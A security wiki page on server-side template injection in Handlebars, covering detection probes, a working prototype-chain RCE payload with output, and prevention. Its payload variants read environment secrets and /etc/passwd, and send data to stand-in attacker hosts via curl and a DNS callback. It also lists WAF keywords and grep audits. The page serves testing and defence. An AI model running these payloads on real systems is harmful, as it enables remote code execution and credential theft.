# SSTI in Handlebars

Handlebars is logic-less by design and has no expression evaluator at all, so reaching code execution requires walking the JavaScript prototype chain to `Function` — a technique the library has blocked by default since 4.6.0 but which still lands on pinned old versions and on apps that re-enable prototype access.

> [!warning] Authorised use only
> The chain below constructs and calls a `Function` object on the server. It is remote code execution against a Node.js process. Use it only on systems you own or are explicitly authorised to test.

---

## Overview

Handlebars deliberately refuses to evaluate arbitrary expressions. `{{7*7}}` is not "unsupported" — it is a **parse error**, because `*` is not a legal character in a Handlebars path expression:

```javascript
const Handlebars = require('handlebars');
Handlebars.compile("{{7*7}}")({});
// Error: Parse error on line 1:
```

That single fact makes the standard SSTI math probe useless here, and it is the most common reason Handlebars injection is missed. The tell is different: Handlebars resolves a **path** against the current context. Injecting `{{this}}` renders the context object, and a plain JavaScript object stringifies to a distinctive marker.

```javascript
Handlebars.compile("{{this}}")({});   // -> "[object Object]"
```

*(Both verified against handlebars 4.7.9 on Node.js v24.18.0.)*

This is exactly how the vulnerability class was found in the wild. Mahmoud Gamal's write-up (4 April 2019) describes testing Shopify's **Return Magic** app at the H1-514 live event: the app let shop owners customise return-notification emails with template variables, and entering `{{this}}` produced `[object Object]` in the test email — proving user input was being evaluated server-side in a JavaScript template context.

Because there is no expression language, everything must be done with **helpers**. The relevant ones are all built in:

| Helper | Behaviour used by the attack |
|---|---|
| `{{#with X as \|alias\|}}` | Binds an arbitrary resolved value to a name — the variable primitive |
| `{{#each list}}` | Iterates, and shifts `this` to each element — the context-switch primitive |
| `{{lookup obj "key"}}` | Dynamic property access by string — dodges path-syntax restrictions on names like `constructor` |
| `{{this.push X}}` / `{{this.pop}}` | Method calls on the current context — the call primitive, exploited against arrays |

---

## The prototype-chain payload

The chain assembles a call to `Function(body)()` out of nothing but property lookups and method calls. Read it as five steps:

1. `{{#with "s" as |string|}}` — bind a **string**, giving access to `String.prototype`.
2. `{{#with split as |conslist|}}` — resolve `split`, a prototype method; used as an object whose `push`/`pop` can be abused as a list.
3. `{{lookup string.sub "constructor"}}` — from a function (`String.prototype.sub`) look up `constructor`, which is `Function`.
4. `push` the payload string, so the argument list holds JavaScript source.
5. `string.sub.apply 0 codelist` — `Function.prototype.apply` invokes `Function` with that argument list, compiling and returning the payload; `{{this}}` then calls and renders it.

```handlebars
{{#with "s" as |string|}}
  {{#with split as |conslist|}}
    {{this.pop}}
    {{this.push (lookup string.sub "constructor")}}
    {{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}
      {{this.push "return require('child_process').execSync('id');"}}
      {{this.pop}}
      {{#each conslist}}
        {{#with (string.sub.apply 0 codelist)}}
          {{this}}
        {{/with}}
      {{/each}}
    {{/with}}
  {{/with}}
{{/with}}
```

### `require` is not in scope — use `process.mainModule`

Running the payload above verbatim against handlebars 4.0.12 produces:

```text
ReferenceError: require is not defined
```

This error is *good news*: it proves the `Function` constructor was reached and the body executed. `require` is a module-scoped variable injected by the CommonJS loader, but a `Function` body is compiled in **global scope**, where `require` does not exist. Reach the loader through the global object instead:

```handlebars
{{this.push "return global.process.mainModule.require('child_process').execSync('id').toString();"}}
```

Verified output on handlebars 4.0.12 / Node.js v24.18.0 (whitespace from the surrounding block helpers retained, and note Handlebars HTML-escapes the result, turning `=` into `&#x3D;`):

```text
s
    2
    [object Object]
      function Function() { [native code] }
      2
      [object Object]
          uid&#x3D;1001(labuser) gid&#x3D;1001(labuser) groups&#x3D;1001(labuser),...
```

Swap the body for anything else once the chain is proven:

```handlebars
{{this.push "return global.process.env.AWS_SECRET_ACCESS_KEY;"}}
{{this.push "return global.process.mainModule.require('fs').readFileSync('/etc/passwd').toString();"}}
{{this.push "return global.process.mainModule.require('child_process').execSync('curl http://ATTACKER/$(id|base64 -w0)').toString();"}}
```

### As an HTTP request

```http
POST /settings/email-template HTTP/1.1
Host: shop.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

body=%7B%7B%23with+%22s%22+as+%7Cstring%7C%7D%7D%7B%7B%23with+split+as+%7Cconslist%7C%7D%7D%7B%7Bthis.pop%7D%7D...
```

```http
HTTP/1.1 302 Found
Location: /settings/email-template?saved=1
```

The response is a redirect and carries nothing useful — the render happens later, when the template is used to build an outbound email. Handlebars injection is very often **stored and blind** for exactly this reason; see the blind section below.

---

## Modern Handlebars blocks this by default

From version **4.6.0** onward, per the project's release notes: *"Handlebars forbids accessing prototype properties and methods of the context object by default. The reason are various security issues that arise from this possibility."*

Running the classic chain against handlebars 4.7.9 produces a refusal rather than a shell:

```text
Handlebars: Access has been denied to resolve the property "split" because it is not an "own property" of its parent.
You can add a runtime option to disable the check or this warning:
See https://handlebarsjs.com/api-reference/runtime-options.html#options-to-control-prototype-access for details
```

The template still renders — it just renders **empty** where the chain would have been. A silent empty result is therefore *not* evidence that Handlebars is absent; it is evidence the guard is doing its job.

Four runtime options control the guard:

| Option | Since | Effect |
|---|---|---|
| `allowedProtoProperties` | 4.6.0 | Map of specific non-method prototype properties to permit |
| `allowedProtoMethods` | 4.6.0 | Map of specific prototype methods to permit |
| `allowProtoPropertiesByDefault` | 4.7.0 | Boolean, default `false` — permit all prototype properties. `__proto__` stays forbidden |
| `allowProtoMethodsByDefault` | 4.7.0 | Boolean, default `false` — permit all prototype methods |

`constructor`, `__defineGetter__`, `__defineSetter__`, `__lookupGetter__` and `__lookupSetter__` remain forbidden *even when these options are set to true*. That blocklist is why re-enabling prototype access with `allowProtoPropertiesByDefault: true` on 4.7.9 does **not** restore the classic chain — the verified failure becomes a different error, `Function.prototype.apply was called on #<Object>, which is an object and not a function`, because `constructor` never resolves.

Two consequences for testers:

- **Version matters more than anything else.** Fingerprint it (`package.json`, source maps, `X-Powered-By`, an npm-audit output in a leaked artefact) before concluding the app is safe.
- **The `allow-prototype-access` shim is a live risk.** Applications that use Mongoose or class-based models often add `@handlebars/allow-prototype-access` or set `allowProtoPropertiesByDefault: true` to make their models render. That reopens a large part of the attack surface; the maintained blocklist is then the only thing left.

**CVE-2021-23369** covers a further, distinct case: *"The package handlebars before 4.7.7 are vulnerable to Remote Code Execution (RCE) when selecting certain compiling options to compile templates coming from an untrusted source."* NVD published it on 12 April 2021 with a CVSS v3.1 base score of **9.8 (Critical)**, vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`; NVD records no CWE for it. Anything below 4.7.7 should be treated as exploitable regardless of the 4.6.0 guard.

---

## Blind and stored Handlebars injection

Email-template features are the canonical sink, so plan for no reflection at all.

```handlebars
{{! DNS callback — no output channel needed }}
{{#with "s" as |string|}}{{#with split as |conslist|}}{{this.pop}}
{{this.push (lookup string.sub "constructor")}}{{this.pop}}
{{#with string.split as |codelist|}}{{this.pop}}
{{this.push "global.process.mainModule.require('dns').lookup(require('os').hostname()+'.ATTACKER.oast.site',()=>{});"}}
{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
{{/with}}{{/with}}{{/with}}
```

Cheaper first-stage probes that do not require the full chain:

| Probe | Interpretation |
|---|---|
| `{{this}}` | `[object Object]` in the delivered email → server-side JS template context |
| `{{7*7}}` | Template fails to send / error logged → a strict Handlebars parser saw the input |
| `{{#if true}}A{{else}}B{{/if}}` | Renders `A` → block helpers are being executed, not escaped |
| `{{lookup . "constructor"}}` | Empty on ≥4.6.0, `function Object()...` on older builds — a one-shot version oracle |

---

## Impact

| Consequence | Detail |
|---|---|
| Remote code execution | `Function` constructor reached → arbitrary JavaScript in the Node process |
| Full host command execution | `process.mainModule.require('child_process').execSync` |
| Secret disclosure | `process.env` on Node commonly holds API keys, `DATABASE_URL`, cloud credentials |
| Arbitrary file read/write | `require('fs')` at the service account's privilege |
| Internal pivot | `require('http')` from inside the VPC — see [[Blind-SSRF]] and [[SSRF-to-Cloud-Metadata]] |
| Multi-tenant blast radius | SaaS template features render tenant-authored templates in a shared worker; one tenant reaches every tenant's data |
| Denial of service | Even with the prototype guard active, hostile templates can be crafted to crash the process (cited by the Handlebars maintainers as a reason for the 4.6.0 default) |

---

## Detection

**Runtime signals for defenders.**

- The prototype-access refusal message itself is a high-fidelity IDS signal. Any occurrence of `Access has been denied to resolve the property` in application logs means someone submitted a template that tried to traverse a prototype. Legitimate templates written against the documented API never trigger it.
- Handlebars `Error: Parse error on line N` from a user-supplied template field — normal users do not produce parse errors in bulk.
- The Node process spawning a child (`child_process`), or `dns.lookup` for a domain it has never resolved before. A rendering worker should have a tiny, static syscall and egress profile.
- Outbound DNS containing a hostname label — the blind callback shape.
- WAF rules matching `{{#with`, `{{lookup`, `constructor`, `mainModule`, `child_process`, `__proto__` inside fields that feed template compilation. Do **not** rely on blocking `{{7*7}}`; it never appears in a real Handlebars payload.

**Code review.** The bug is always "template source came from a request or a database row":

```bash
grep -rn "Handlebars.compile\|handlebars.compile\|\.precompile(" src/
grep -rn "allowProtoPropertiesByDefault\|allowProtoMethodsByDefault\|allowedProtoMethods" src/
grep -rn "allow-prototype-access" package.json src/
npm ls handlebars           # version is the single most important fact
```

Treat `Handlebars.compile(row.emailBody)` as critical and `Handlebars.compile(fs.readFileSync(...))` as fine. If `allowProtoPropertiesByDefault: true` appears anywhere near a compile of non-static source, that is the finding.

**For testers.** Probe with `{{this}}` and a block helper rather than arithmetic, prioritise stored sinks (email templates, invoice templates, notification bodies, webhook payload templates), and always establish the library version before declaring the app safe. [[Detecting-SSTI]] covers the cross-engine probe matrix; SSTImap ships no dedicated Handlebars plugin, so this engine is largely a manual exercise — see [[SSTI-Tooling]].

---

## Remediation

1. **Upgrade to at least 4.7.7**, which closes CVE-2021-23369, and keep the 4.6.0+ prototype guard at its default. This is the single highest-value action.

2. **Never re-enable prototype access on templates you did not write.**

   ```javascript
   // Dangerous when `src` is tenant-authored
   Handlebars.compile(src)(ctx, { allowProtoPropertiesByDefault: true });

   // Better: allow exactly the accessors your models need
   Handlebars.compile(src)(ctx, {
     allowedProtoProperties: { fullName: true },
     allowedProtoMethods:    { displayName: true },
   });
   ```

3. **Pass plain data, not model instances.** The reason teams reach for `allow-prototype-access` is that they hand Mongoose documents or class instances straight to the template. Call `.toObject()` / `.toJSON()` / build an explicit DTO instead, and the guard stops getting in the way.

4. **Compile static templates only.** Load templates from files under version control. If tenants must supply layout, give them a constrained placeholder syntax you substitute yourself, or a genuinely sandboxed engine — Handlebars' logic-less design is a *style* choice, not a security boundary, and the maintainers say so.

5. **Isolate the renderer.** Render tenant templates in a dedicated worker process (or a short-lived container) with no ambient credentials in `process.env`, a read-only filesystem, no egress, and a seccomp profile forbidding process creation. This converts an RCE into a contained failure.

6. **Set a compile timeout / resource cap**, since hostile templates can hang or exhaust the worker even when the prototype guard blocks code execution.

7. **Separate the XSS question.** `{{{triple}}}` and `Handlebars.SafeString` disable HTML escaping. That is [[Cross-Site-Scripting(XSS)]] in the rendered output and needs its own fix; it is not what makes SSTI here dangerous.

---

## References

- [Mahmoud Gamal — Handlebars template injection and RCE in a Shopify app](http://mahmoudsec.blogspot.com/2019/04/handlebars-template-injection-and-rce.html) (4 April 2019) — the original Return Magic write-up; source of the `{{this}}` → `[object Object]` tell.
- [Handlebars — Runtime options: controlling prototype access](https://handlebarsjs.com/api-reference/runtime-options.html#options-to-control-prototype-access) — the four options, their introducing versions, and the permanent `constructor` / `__defineGetter__` / `__defineSetter__` / `__lookupGetter__` / `__lookupSetter__` blocklist.
- [Handlebars release notes](https://github.com/handlebars-lang/handlebars.js/blob/master/release-notes.md) — the 4.6.0 default change and its rationale.
- [NVD — CVE-2021-23369](https://nvd.nist.gov/vuln/detail/CVE-2021-23369) — handlebars before 4.7.7, RCE with certain compiling options; CVSS v3.1 9.8.
- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) — detect / identify / exploit methodology.
- [PayloadsAllTheThings — SSTI (JavaScript)](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note for the SSTI class and engine-selection flow.
- [[Detecting-SSTI]] — probe matrix, including why the arithmetic probe fails against logic-less engines.
- [[SSTI-Sandbox-Escapes]] — the recurring "reach a class loader or a builtins map by traversal" pattern that this chain instantiates in JavaScript.
- [[SSTI-Tooling]] — automated coverage, and where it stops for Handlebars.
- [[SSTI-in-ERB]] — the opposite extreme: an engine with no sandbox to escape at all.
- [[Code-Injection]] — the broader class of getting host-language code to execute.
- [[Blind-SSRF]] — out-of-band confirmation for stored, non-reflecting sinks.
- [[SSRF-to-Cloud-Metadata]] — where a Node RCE typically pivots next.
- [[Cross-Site-Scripting(XSS)]] — the separate bug caused by `{{{triple-stash}}}` and `SafeString`.
